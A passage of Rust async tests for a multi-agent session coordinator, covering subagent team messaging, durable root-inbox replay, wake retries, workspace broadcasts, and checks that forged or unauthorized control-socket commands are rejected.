        entries: HashMap::new(),
        task_names: HashMap::new(),
        parking: None,
        resume_after_restore: Vec::new(),
    }));
    let (busy, broken) = {
        let mut table = table.lock().await;
        let busy = table.reserve("busy", &launch()).unwrap().session_id;
        let broken = table.reserve("broken", &launch()).unwrap().session_id;
        (busy, broken)
    };
    let pool_timeout = anyhow::Error::from(sqlx::Error::PoolTimedOut);
    assert!(matches!(
        finish_agent(&table, busy, Some(pool_timeout)).await,
        Some(SubagentActivity::Completed { .. })
    ));
    assert!(matches!(
        finish_agent(&table, broken, Some(anyhow::anyhow!("provider rejected"))).await,
        Some(SubagentActivity::Failed { .. })
    ));
    let table = table.lock().await;
    assert_eq!(table.entries[&busy].snapshot.status, SubagentStatus::Ready);
    assert!(table.entries[&busy].dormant, "a parked child can be woken");
    assert_eq!(
        table.entries[&broken].snapshot.status,
        SubagentStatus::Failed
    );
}

#[tokio::test]
async fn child_messages_are_team_scoped_and_can_report_to_root() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let worker = coordinator
        .table
        .lock()
        .await
        .reserve("worker", &launch())
        .unwrap();
    bind_test_team(directory.path(), store.as_ref(), root, &[worker.session_id]).await;
    let mut wake = coordinator.subscribe_root_messages();
    let mut activity = coordinator.subscribe();

    coordinator
        .send_message_as(worker.session_id, "/root", "blocked on an API decision")
        .await
        .unwrap();
    let projected = activity.recv().await.unwrap();
    assert!(matches!(
        projected,
        SubagentActivity::SessionEvent {
            event: SessionEvent {
                kind: SessionEventKind::Message {
                    actor: crate::EventActor::Assistant,
                    status: MessageStatus::Complete,
                    ref text,
                    ..
                },
                ..
            },
            ..
        } if text == "blocked on an API decision"
    ));
    assert!(matches!(
        wake.try_recv(),
        Err(broadcast::error::TryRecvError::Empty)
    ));
    let notifications = coordinator.take_root_inbox().await;
    assert_eq!(notifications.len(), 1);
    assert_eq!(notifications[0].delivery, PromptDelivery::Steer);

    coordinator
        .followup_task_as(worker.session_id, "/root", "please review")
        .await
        .unwrap();
    let followup = wake.recv().await.unwrap();
    assert!(followup.text.contains("please review"));
    assert!(coordinator.take_root_inbox().await.is_empty());
    let receipt = coordinator
        .call_tool_as(
            worker.session_id,
            "send_message",
            json!({
                "target": "/root", "message": "explicit wake", "wake": true
            }),
        )
        .await
        .unwrap();
    assert_eq!(receipt["delivery_mode"], "boundary");
    assert!(wake.recv().await.unwrap().text.contains("explicit wake"));
    scratch.discard().await;
}

#[tokio::test]
async fn durable_root_inbox_poll_replays_a_report_when_wake_delivery_was_missed() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let worker = coordinator
        .table
        .lock()
        .await
        .reserve("worker", &launch())
        .unwrap();
    bind_test_team(directory.path(), store.as_ref(), root, &[worker.session_id]).await;

    // No root receiver exists. The durable inbox must retain the wake and
    // replay it when the root session reconnects.
    coordinator
        .followup_task_as(worker.session_id, "/root", "durable result")
        .await
        .unwrap();

    let mut wake = coordinator.subscribe_root_messages();
    let reports = coordinator.refresh_root_inbox_reports().await.unwrap();
    assert_eq!(reports.len(), 1);
    let (message_id, SubagentActivity::SessionEvent { event, .. }) = &reports[0] else {
        panic!("expected a durable child report projection");
    };
    assert!(matches!(
        &event.kind,
        SessionEventKind::Message {
            actor: crate::EventActor::Assistant,
            text,
            status: MessageStatus::Complete,
            ..
        } if text == "durable result"
    ));
    coordinator.mark_root_message_projected(*message_id).await;
    coordinator.wake_pending_root_messages().await;
    let wake = wake.recv().await.unwrap();
    assert_eq!(wake.delivery, PromptDelivery::Steer);
    assert!(wake.text.contains("durable result"));
    assert!(coordinator.take_root_inbox().await.is_empty());
    scratch.discard().await;
}

struct RootTeamExecutor {
    team: Arc<StdMutex<Option<SubagentCoordinator>>>,
    calls: Arc<AtomicUsize>,
    called: Arc<tokio::sync::Notify>,
}

#[async_trait::async_trait]
impl crate::AgentTurnExecutor for RootTeamExecutor {
    async fn execute(
        &self,
        turn: crate::AgentTurn,
        _events: mpsc::Sender<SessionEventKind>,
        _controls: Option<mpsc::Receiver<crate::AgentTurnControl>>,
    ) -> Result<crate::AgentTurnResult> {
        *self.team.lock().unwrap() = turn.agent_tools.subagents.clone();
        self.calls.fetch_add(1, Ordering::SeqCst);
        self.called.notify_one();
        Ok(crate::AgentTurnResult {
            provider_session_id: None,
            final_text: String::new(),
        })
    }
}

// Failure mode: an idle root backs off its durable-inbox sweep, and a child's
// send_message report reaches the root only through that sweep. The report
// then waited seconds for the next backed-off sweep instead of steering at once.
// Without multiplayer nothing is committed, so only the in-process wake helps.
#[tokio::test]
async fn a_child_report_reaches_a_backed_off_idle_root_promptly() {
    child_report_reaches_a_backed_off_idle_root(true).await;
}

#[tokio::test]
async fn a_child_report_reaches_a_backed_off_single_player_root_promptly() {
    child_report_reaches_a_backed_off_idle_root(false).await;
}

async fn child_report_reaches_a_backed_off_idle_root(multiplayer: bool) {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let team = Arc::new(StdMutex::new(None));
    let calls = Arc::new(AtomicUsize::new(0));
    let called = Arc::new(tokio::sync::Notify::new());
    let executor = Arc::new(RootTeamExecutor {
        team: Arc::clone(&team),
        calls: Arc::clone(&calls),
        called: Arc::clone(&called),
    });
    let (commands, command_rx) = mpsc::channel(8);
    let (events, mut event_rx) = mpsc::channel(256);
    tokio::spawn(async move { while event_rx.recv().await.is_some() {} });
    let actor = tokio::spawn({
        let session_root = directory.path().to_path_buf();
        let store: Arc<dyn crate::SessionStore> = store.clone();
        async move {
            let writer = crate::SessionWriterLease::acquire(session_root.join("root.lock"))?;
            crate::run_agent_session_with_store_and_writer(
                &session_root,
                root,
                LaunchSession {
                    cwd: session_root.clone(),
                    initial_prompt: Some("start the team".to_string()),
                    capabilities: crate::SessionCapabilities {
                        multiplayer,
                        ..launch().capabilities
                    },
                    ..launch()
                },
                command_rx,
                events,
                executor,
                store,
                writer,
            )
            .await
        }
    });
    tokio::time::timeout(Duration::from_secs(20), called.notified())
        .await
        .expect("the first root turn runs");
    let coordinator = team
        .lock()
        .unwrap()
        .clone()
        .expect("the root owns its team");
    let worker = coordinator
        .table
        .lock()
        .await
        .reserve("worker", &launch())
        .unwrap();
    bind_test_team(directory.path(), store.as_ref(), root, &[worker.session_id]).await;
    // Unchanged sweeps double their interval, so the next one is now seconds away.
    tokio::time::sleep(Duration::from_secs(7)).await;
    assert_eq!(calls.load(Ordering::SeqCst), 1);

    coordinator
        .send_message_as(worker.session_id, "/root", "blocked on an API decision")
        .await
        .unwrap();
    // The backed-off sweep is still about six seconds away; a loaded host must
    // not turn a prompt wake into a failure.
    tokio::time::timeout(Duration::from_secs(3), called.notified())
        .await
        .expect("the report reaches the root without waiting for a backed-off sweep");
    assert_eq!(calls.load(Ordering::SeqCst), 2);

    commands
        .send(HostCommand::Stop { session_id: root })
        .await
        .unwrap();
    let _ = tokio::time::timeout(Duration::from_secs(5), actor).await;
    scratch.discard().await;
}

#[tokio::test]
async fn durable_root_wake_retries_after_the_receiver_is_lost() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let worker = coordinator
        .table
        .lock()
        .await
        .reserve("worker", &launch())
        .unwrap();
    bind_test_team(directory.path(), store.as_ref(), root, &[worker.session_id]).await;

    // A broadcast can report success even when the receiver disappears
    // before reading it. The durable poll must retry after the grace
    // interval instead of treating that send as an acknowledgement.
    let first_wake = coordinator.subscribe_root_messages();
    coordinator
        .followup_task_as(worker.session_id, "/root", "retry this report")
        .await
        .unwrap();
    drop(first_wake);

    tokio::time::sleep(ROOT_MESSAGE_RETRY_INTERVAL + Duration::from_millis(25)).await;
    let mut wake = coordinator.subscribe_root_messages();
    let reports = coordinator.refresh_root_inbox_reports().await.unwrap();
    assert_eq!(reports.len(), 1);
    let (message_id, _) = &reports[0];
    coordinator.mark_root_message_projected(*message_id).await;
    coordinator.wake_pending_root_messages().await;

    let message = wake.recv().await.unwrap();
    assert_eq!(message.delivery, PromptDelivery::Steer);
    assert!(message.text.contains("retry this report"));
    scratch.discard().await;
}

#[tokio::test]
async fn sibling_messages_use_the_shared_team_directory() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let mut table = coordinator.table.lock().await;
    let sender = table.reserve("sender", &launch()).unwrap();
    let recipient = table.reserve("recipient", &launch()).unwrap();
    let (commands, mut received) = mpsc::channel(1);
    let entry = table.entries.get_mut(&recipient.session_id).unwrap();
    entry.snapshot.status = SubagentStatus::Running;
    entry.snapshot.lifecycle = Some(SubagentLifecycle::Running);
    entry.commands = Some(commands);
    drop(table);
    bind_test_team(
        directory.path(),
        store.as_ref(),
        root,
        &[sender.session_id, recipient.session_id],
    )
    .await;

    coordinator
        .send_message_as(sender.session_id, "recipient", "share the benchmark")
        .await
        .unwrap();
    let HostCommand::TeamPrompt {
        session_id,
        text,
        delivery,
        ..
    } = received.recv().await.unwrap()
    else {
        panic!("expected prompt");
    };
    assert_eq!(session_id, recipient.session_id);
    assert_eq!(delivery, PromptDelivery::Steer);
    assert!(text.contains("Team message from /root/sender"));
    assert!(text.contains("share the benchmark"));

    coordinator
        .send_message_with_options_as(
            sender.session_id,
            "recipient",
            "non-urgent benchmark note",
            TeamMessageOptions {
                delivery: Some(PromptDelivery::Queue),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert!(matches!(
        received.recv().await.unwrap(),
        HostCommand::TeamPrompt {
            delivery: PromptDelivery::Queue,
            wake: false,
            ..
        }
    ));

    let broadcast = coordinator
        .broadcast_message_as(sender.session_id, "team checkpoint")
        .await
        .unwrap();
    let HostCommand::TeamPrompt {
        message_id,
        delivery,
        ..
    } = received.recv().await.unwrap()
    else {
        panic!("expected broadcast prompt");
    };
    assert_eq!(message_id, broadcast.message_id);
    assert_eq!(delivery, PromptDelivery::Steer);
    assert_eq!(
        coordinator.take_root_inbox().await[0].message_id,
        broadcast.message_id
    );
    let workspace = store
        .workspace_store()
        .await
        .unwrap()
        .expect("session store exposes the canonical workspace projection");
    let binding = store
        .workspace_binding(recipient.session_id)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(
        workspace
            .deliveries_after(binding.workspace_id, binding.participant_id, 0, 10)
            .await
            .unwrap()
            .iter()
            .filter(|delivery| delivery.sequence > 0)
            .count(),
        3
    );
    coordinator
        .acknowledge_message_for_session(recipient.session_id, broadcast.message_id)
        .await
        .unwrap();
    assert!(
        coordinator
            .unread_messages_for_session(recipient.session_id)
            .await
            .unwrap()
            .iter()
            .all(|message| message.message_id != broadcast.message_id)
    );
    scratch.discard().await;
}

#[tokio::test]
async fn waking_a_child_preserves_queued_team_message_provenance() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let executor = RecordingPeerExecutor::default();
    let mut child_launch = launch();
    child_launch.cwd = directory.path().to_path_buf();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        child_launch.clone(),
        2,
        Arc::new(executor.clone()),
        store.clone(),
    )
    .unwrap();
    let child = {
        let mut table = coordinator.table.lock().await;
        let child = table.reserve("worker", &child_launch).unwrap();
        table
            .entries
            .get_mut(&child.session_id)
            .unwrap()
            .snapshot
            .status = SubagentStatus::Ready;
        table
            .entries
            .get_mut(&child.session_id)
            .unwrap()
            .snapshot
            .lifecycle = Some(SubagentLifecycle::Ready);
        child
    };
    bind_test_team(directory.path(), store.as_ref(), root, &[child.session_id]).await;
    let routed = coordinator
        .route_message_with_options_as(
            root,
            "worker",
            "the paused worker's report",
            TeamMessageOptions::default(),
        )
        .await
        .unwrap();
    // A sender told "dispatched" assumes an idle worker will act on it; it
    // only reads its inbox once woken.
    assert_eq!(
        routed_message_json(
            RoutedTeamMessage {
                receipt: None,
                dispatched_locally: routed.dispatched_locally,
                relay_pending: routed.relay_pending,
                awaiting_wake: routed.awaiting_wake,
            },
            "queued"
        )["delivery_state"],
        "queued_idle"
    );
    let message_id = routed.receipt.unwrap().message_id;
    let mut activity = coordinator.subscribe();

    coordinator
        .start_reserved(child.clone(), child_launch, false)
        .await
        .unwrap();
    let actor = tokio::time::timeout(Duration::from_secs(5), async {
        loop {
            let item = activity.recv().await;
            if let Ok(SubagentActivity::SessionEvent { event, .. }) = item
                && let SessionEventKind::Message {
                    message_id: id,
                    actor,
                    ..
                } = event.kind
                && id == message_id
            {
                break actor;
            }
        }
    })
    .await
    .expect("the awakened child journals its queued inbox");
    assert_eq!(actor, EventActor::System);
    assert!(executor.prompts.lock().unwrap().is_empty());

    coordinator.stop_all().await;
    scratch.discard().await;
}

#[tokio::test]
async fn a_cross_participant_message_names_a_reply_target_the_recipient_can_reach() {
    // "/root" resolves to the reader's OWN root in every process, so telling a
    // peer to reply there addressed it back to itself and failed as "message
    // recipient must differ from its author". A peer must be handed its
    // sender's participant address instead.
    let directory = tempdir().unwrap();
    let first = Uuid::new_v4();
    let second = Uuid::new_v4();
    let workspace_id = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store
        .create_session_in_workspace(first, workspace_id)
        .await
        .unwrap();
    store
        .create_session_in_workspace(second, workspace_id)
        .await
        .unwrap();
    let workspace = store.workspace_store().await.unwrap().unwrap();
    let human = crate::local_human_participant_id("Human");
    for (session, label) in [(first, "First root"), (second, "Second root")] {
        workspace
            .ensure_execution_workspace(
                workspace_id,
                "shared project",
                human,
                "Human",
                session,
                label,
            )
            .await
            .unwrap();
    }
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        first,
        launch(),
        1,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store,
    )
    .unwrap();

    let (inbox, _receipt) = coordinator
        .persist_team_message(
            first,
            second,
            "/root",
            "density pass is done",
            crate::contract::PromptDelivery::Queue,
            DeliveryMode::NextTurn,
            TeamMessageOptions::default(),
        )
        .await
        .unwrap();

    assert!(
        inbox.text.contains(&format!("participant:{first}")),
        "a peer in another process must be given an addressable reply target, got: {}",
        inbox.text
    );
    assert!(
        !inbox.text.contains("target \"/root\""),
        "\"/root\" addresses the recipient back to itself, got: {}",
        inbox.text
    );
    // Both sessions are /root of their own trees, so the sender's path is
    // qualified as another session's rather than shown bare.
    assert!(inbox.text.contains(&format!(
        "Team message from /root of another session (participant:{first}):"
    )));
    scratch.discard().await;
}

#[tokio::test]
async fn independent_sessions_share_workspace_broadcasts_exactly_once() {
    let directory = tempdir().unwrap();
    let first = Uuid::new_v4();
    let second = Uuid::new_v4();
    let workspace_id = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store
        .create_session_in_workspace(first, workspace_id)
        .await
        .unwrap();
    store
        .create_session_in_workspace(second, workspace_id)
        .await
        .unwrap();
    let workspace = store.workspace_store().await.unwrap().unwrap();
    let human = crate::local_human_participant_id("Human");
    workspace
        .ensure_execution_workspace(
            workspace_id,
            "shared project",
            human,
            "Human",
            first,
            "First root",
        )
        .await
        .unwrap();
    workspace
        .ensure_execution_workspace(
            workspace_id,
            "shared project",
            human,
            "Human",
            second,
            "Second root",
        )
        .await
        .unwrap();
    let first_coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        first,
        launch(),
        1,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let second_coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        second,
        launch(),
        1,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store,
    )
    .unwrap();

    let receipt = first_coordinator
        .broadcast_message_as(first, "workspace checkpoint")
        .await
        .unwrap();
    assert!(receipt.recipient_ids.contains(&second));
    assert_eq!(
        receipt.recipient_ids.len(),
        2,
        "the other root and human participant receive the workspace broadcast"
    );
    let unread = second_coordinator
        .unread_messages_for_session(second)
        .await
        .unwrap();
    assert_eq!(unread.len(), 1);
    assert_eq!(unread[0].message_id, receipt.message_id);
    second_coordinator
        .acknowledge_message_for_session(second, receipt.message_id)
        .await
        .unwrap();
    assert!(
        second_coordinator
            .unread_messages_for_session(second)
            .await
            .unwrap()
            .is_empty()
    );

    let roster = first_coordinator
        .call_tool_as(first, "list_workspace_participants", json!({}))
        .await
        .unwrap();
    assert!(
        roster["participants"]
            .as_array()
            .is_some_and(|participants| {
                participants
                    .iter()
                    .any(|entry| entry["participant"]["id"] == second.to_string())
            })
    );
    let direct = first_coordinator
        .call_tool_as(
            first,
            "send_message",
            json!({
                "target": format!("participant:{second}"),
                "message": "participant-addressed checkpoint"
            }),
        )
        .await
        .unwrap();
    assert_eq!(direct["recipient_count"], 1);
    let direct_id: Uuid = serde_json::from_value(direct["message_id"].clone()).unwrap();
    assert!(
        second_coordinator
            .unread_messages_for_session(second)
            .await
            .unwrap()
            .iter()
            .any(|message| message.message_id == direct_id)
    );
    scratch.discard().await;
}

// A hosted child has no socket. Exercise the real root socket and both root
// actor loops; type checking cannot catch delivery into the wrong journal or
// a retry executing twice. No provider is called by this executor.
#[cfg(unix)]
#[tokio::test]
async fn cross_workspace_child_messages_use_the_root_manager_and_child_journal() {
    let directory = tempfile::Builder::new()
        .prefix("borg-child-")
        .tempdir_in("/tmp")
        .unwrap();
    let root = Uuid::new_v4();
    let sender = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(sender).await.unwrap();
    bind_test_team(directory.path(), store.as_ref(), sender, &[]).await;
    let mut request = launch();
    request.cwd = directory.path().to_path_buf();
    let executor = Arc::new(ControlledPeerExecutor {
        calls: Arc::new(AtomicUsize::new(0)),
        first_started: Arc::new(tokio::sync::Notify::new()),
        release_first: Arc::new(tokio::sync::Notify::new()),
    });
    let sender_team = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        sender,
        request.clone(),
        2,
        executor.clone(),
        store.clone(),
    )
    .unwrap();
    let writer =
        crate::SessionWriterLease::acquire(directory.path().join(format!("{root}.lock"))).unwrap();
    let socket = crate::session_control_socket_path(directory.path(), root);
    let (commands, receiver) = mpsc::channel(64);
    let (events, mut output) = mpsc::channel(1024);
    let server = crate::LocalSessionControlServer::start_with_durable_prompt_admissions(
        socket.clone(),
        root,
        &writer,
        commands.clone(),
        None,
        store.clone(),
    )
    .unwrap();
    let actor_root = directory.path().to_path_buf();
    let actor_store = store.clone();
    let actor_executor = executor.clone();
    let actor = tokio::spawn(async move {
        crate::run_agent_session_with_store_and_writer(
            &actor_root,
            root,
            request,
            receiver,
            events,
            actor_executor,
            actor_store,
            writer,
        )
        .await
    });
    async fn next(output: &mut mpsc::Receiver<SessionEvent>) -> SessionEvent {
        tokio::time::timeout(Duration::from_secs(20), output.recv())
            .await
            .unwrap()
            .expect("root actor ended")
    }
    loop {
        if matches!(
            next(&mut output).await.kind,
            SessionEventKind::StatusChanged {
                status: SessionStatus::Ready,
                ..
            }
        ) {
            break;
        }
    }
    let ensure_id = Uuid::new_v4();
    commands
        .send(HostCommand::Subagent {
            session_id: root,
            action: crate::SubagentAction::Ensure {
                request_id: ensure_id,
                task_name: "recipient".into(),
                provider: CodingProvider::Codex,
                model: Some(
                    CodingProvider::Codex
                        .model_catalog()
                        .unwrap()
                        .default_model
                        .into(),
                ),
                effort: Some("high".into()),
            },
        })
        .await
        .unwrap();
    let child = loop {
        if let SessionEventKind::SubagentControl {
            request_id,
            outcome,
        } = next(&mut output).await.kind
            && request_id == ensure_id
        {
            let crate::SubagentControlOutcome::Accepted { agent } = outcome else {
                panic!("child ensure failed: {outcome:?}");
            };
            break agent.session_id;
        }
    };
    assert_eq!(store.owning_root_session(child).await.unwrap(), Some(root));
    assert!(!crate::session_control_socket_path(directory.path(), child).exists());

    // Hold a root turn while its manager delivers to the child. The root must
    // not consume the child's prompt or wait for its own model turn to finish.
    let started = executor.first_started.notified();
    let root_message_id = Uuid::new_v4();
    commands
        .send(HostCommand::Prompt {
            session_id: root,
            message_id: root_message_id,
            text: "hold root turn".into(),
            attachments: vec![],
            output_schema: None,
            delivery: PromptDelivery::Steer,
        })
        .await
        .unwrap();
    tokio::time::timeout(Duration::from_secs(20), started)
        .await
        .unwrap();
    let mut ids = Vec::new();
    for active in [true, false] {
        if !active {
            executor.release_first.notify_one();
            loop {
                if matches!(
                    next(&mut output).await.kind,
                    SessionEventKind::StatusChanged {
                        status: SessionStatus::Ready,
                        ..
                    }
                ) {
                    break;
                }
            }
        }
        let message_id = if active {
            let (message, receipt) = sender_team
                .persist_team_message(
                    sender,
                    child,
                    "/root",
                    "child handoff while root steers",
                    PromptDelivery::Steer,
                    DeliveryMode::Wake,
                    TeamMessageOptions::default(),
                )
                .await
                .unwrap();
            // Both sends are synchronous: the root's steer batch must leave
            // the child's following handoff for its own session dispatch.
            let mut permits = commands.reserve_many(2).await.unwrap();
            permits.next().unwrap().send(HostCommand::Prompt {
                session_id: root,
                message_id: root_message_id,
                text: "hold root turn".into(),
                attachments: vec![],
                output_schema: None,
                delivery: PromptDelivery::Steer,
            });
            permits.next().unwrap().send(HostCommand::TeamPrompt {
                session_id: child,
                message_id: message.message_id,
                text: message.text,
                attachments: message.attachments,
                output_schema: None,
                delivery: PromptDelivery::Steer,
                wake: false,
            });
            receipt.unwrap().message_id
        } else {
            let receipt = sender_team.call_tool_as(sender, "followup_task", json!({
                "target": format!("participant:{child}"), "message": "child handoff while root idle"
            })).await.unwrap();
            assert_eq!(receipt["delivery_state"], "dispatched");
            serde_json::from_value(receipt["message_id"].clone()).unwrap()
        };
        ids.push(message_id);
        // Retry carries no new authority or content, including local file paths.
        let retry = HostCommand::TeamPrompt {
            session_id: child,
            message_id,
            text: "forged wire content".into(),
            attachments: vec![PathBuf::from("/must/not/open")],
            output_schema: Some(json!({"forged": true})),
            delivery: PromptDelivery::Queue,
            wake: false,
        };
        crate::send_local_session_command(&socket, child, retry.clone())
            .await
            .unwrap();
        loop {
            let event = next(&mut output).await;
            if let SessionEventKind::SubagentActivity {
                event: Some(event), ..
            } = event.kind
                && matches!(event.kind, SessionEventKind::TurnCompleted { message_id: id, error: None, .. } if id == message_id)
            {
                break;
            }
        }
        crate::send_local_session_command(&socket, child, retry)
            .await
            .unwrap();
        assert!(store.contains_message(child, message_id).await.unwrap());
        assert!(!store.contains_message(root, message_id).await.unwrap());
    }
    commands
        .send(HostCommand::Stop { session_id: root })
        .await
        .unwrap();
    tokio::time::timeout(Duration::from_secs(20), actor)
        .await
        .unwrap()
        .unwrap()
        .unwrap();
    assert_eq!(
        executor.calls.load(Ordering::SeqCst),
        3,
        "one root turn and one turn per durable child message"
    );
    let history = store.read(child).await.unwrap();
    for id in ids {
        assert_eq!(history.iter().filter(|event| matches!(event.kind, SessionEventKind::TurnStarted { message_id, .. } if message_id == id)).count(), 1);
        assert!(history.iter().any(|event| matches!(&event.kind, SessionEventKind::Message {
            message_id, actor: EventActor::System, text, attachments, ..
        } if *message_id == id && text.contains(&format!("participant:{sender}")) && !text.contains("forged") && attachments.is_empty())));
    }
    drop(server);
    scratch.discard().await;
}

// The socket exception is message-only and rooted in canonical ownership, not
// workspace membership. These checks guard a new control-plane trust boundary.
#[cfg(unix)]
#[tokio::test]
async fn child_message_handoff_is_message_only_and_preserves_idle_delivery() {
    let directory = tempfile::Builder::new()
        .prefix("borg-child-")
        .tempdir_in("/tmp")
        .unwrap();
    let root = Uuid::new_v4();
    let sender = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    for id in [root, sender] {
        store.create_session(id).await.unwrap();
    }
    let team = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        4,
        Arc::new(RecordingPeerExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let sender_team = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        sender,
        launch(),
        4,
        Arc::new(RecordingPeerExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let (parent, child) = {
        let mut table = team.table.lock().await;
        let parent = table.reserve("parent", &launch()).unwrap().session_id;
        let child = table
            .reserve_as(parent, "recipient", &launch())
            .unwrap()
            .session_id;
        table.entries.get_mut(&child).unwrap().snapshot.status = SubagentStatus::Ready;
        table.entries.get_mut(&child).unwrap().snapshot.lifecycle = Some(SubagentLifecycle::Ready);
        (parent, child)
    };
    bind_test_team(directory.path(), store.as_ref(), root, &[parent]).await;
    bind_test_team(directory.path(), store.as_ref(), sender, &[]).await;
    let child_workspace = Uuid::new_v4();
    store
        .create_session_in_workspace(child, child_workspace)
        .await
        .unwrap();
    store
        .workspace_store()
        .await
        .unwrap()
        .unwrap()
        .ensure_execution_workspace(
            child_workspace,
            "different workspace",
            crate::local_human_participant_id("Human"),
            "Human",
            child,
            "Worker",
        )
        .await
        .unwrap();
    store.register_child_session(parent, child).await.unwrap();
    team.join_team_workspace(child, "/root/parent/recipient")
        .await
        .unwrap();
    assert_eq!(store.owning_root_session(child).await.unwrap(), Some(root));
    let writer =
        crate::SessionWriterLease::acquire(directory.path().join(format!("{root}.lock"))).unwrap();
    let socket = crate::session_control_socket_path(directory.path(), root);
    let (commands, mut receiver) = mpsc::channel(8);
    let _server = crate::LocalSessionControlServer::start_with_durable_prompt_admissions(
        socket.clone(),
        root,
        &writer,
        commands,
        None,
        store.clone(),
    )
    .unwrap();
    let receipt = sender_team.call_tool_as(sender, "send_message", json!({
        "target": format!("participant:{child}"), "message": "idle notification", "wake": false, "delivery": "queue"
    })).await.unwrap();
    assert_eq!(receipt["delivery_state"], "dispatched");
    let message_id: Uuid = serde_json::from_value(receipt["message_id"].clone()).unwrap();
    assert!(
        matches!(receiver.recv().await.unwrap(), HostCommand::TeamPrompt { session_id, message_id: id, .. } if session_id == child && id == message_id)
    );
    for _ in 0..2 {
        team.deliver_child_message(child, message_id).await.unwrap();
    }
    {
        let table = team.table.lock().await;
        let entry = &table.entries[&child];
        assert!(entry.commands.is_none());
        assert_eq!(entry.inbox.len(), 1);
        assert_eq!(entry.inbox[0].delivery, PromptDelivery::Queue);
    }
    assert!(!store.contains_message(child, message_id).await.unwrap());
    let handoff = |session_id, message_id| HostCommand::TeamPrompt {
        session_id,
        message_id,
        text: "ignored".into(),
        attachments: vec![],
        output_schema: None,
        delivery: PromptDelivery::Steer,
        wake: false,
    };
    for command in [
        HostCommand::Prompt {
            session_id: child,
            message_id,
            text: "not authorized".into(),
            attachments: vec![],
            output_schema: None,
            delivery: PromptDelivery::Steer,
        },
        HostCommand::Stop { session_id: child },
        HostCommand::Configure {
            session_id: child,
            action: crate::SessionConfigAction::SetEffort {
                effort: "low".into(),
            },
        },
        handoff(sender, message_id),    // unrelated session
        handoff(parent, message_id),    // owned, but not this message's audience
        handoff(child, Uuid::new_v4()), // not a durable message
    ] {
        assert!(
            crate::send_local_session_command(&socket, command.session_id().unwrap(), command)
                .await
                .is_err()
        );
    }
    assert!(receiver.try_recv().is_err());
    // A later wake drains the already queued notification without relabeling it.
    let (child_commands, mut child_receiver) = mpsc::channel(4);
    let followup = sender_team
        .route_followup_task_with_options_as(
            sender,
            &format!("participant:{child}"),
            "wake queued work",
            TeamMessageOptions::default(),
        )
        .await
        .unwrap()
        .receipt
        .unwrap();
    {
        let mut table = team.table.lock().await;
        table.max_children = 0;
        table.entries.get_mut(&child).unwrap().dormant = true;
    }
    assert!(
        team.deliver_child_message(child, followup.message_id)
            .await
            .is_err()
    );
    {
        let mut table = team.table.lock().await;
        let entry = table.entries.get_mut(&child).unwrap();
        assert_eq!(
            entry.inbox.len(),
            2,
            "failed wake preserves both durable identities"
        );
        entry.commands = Some(child_commands);
        entry.dormant = false;
    }
    team.deliver_child_message(child, followup.message_id)
        .await
        .unwrap();
    for (expected_id, expected_delivery) in [
        (message_id, PromptDelivery::Queue),
        (followup.message_id, PromptDelivery::Steer),
    ] {
        assert!(
            matches!(child_receiver.try_recv().unwrap(), HostCommand::TeamPrompt { message_id, delivery, .. }
            if message_id == expected_id && delivery == expected_delivery)
        );
    }
    team.table
        .lock()
        .await
        .entries
        .get_mut(&child)
        .unwrap()
        .commands = None;
    let wake = sender_team
        .route_followup_task_with_options_as(
            sender,
            &format!("participant:{child}"),
            "do not restart a stopped worker",
            TeamMessageOptions::default(),
        )
        .await
        .unwrap()
        .receipt
        .unwrap();
    team.table
        .lock()
        .await
        .entries
        .get_mut(&child)
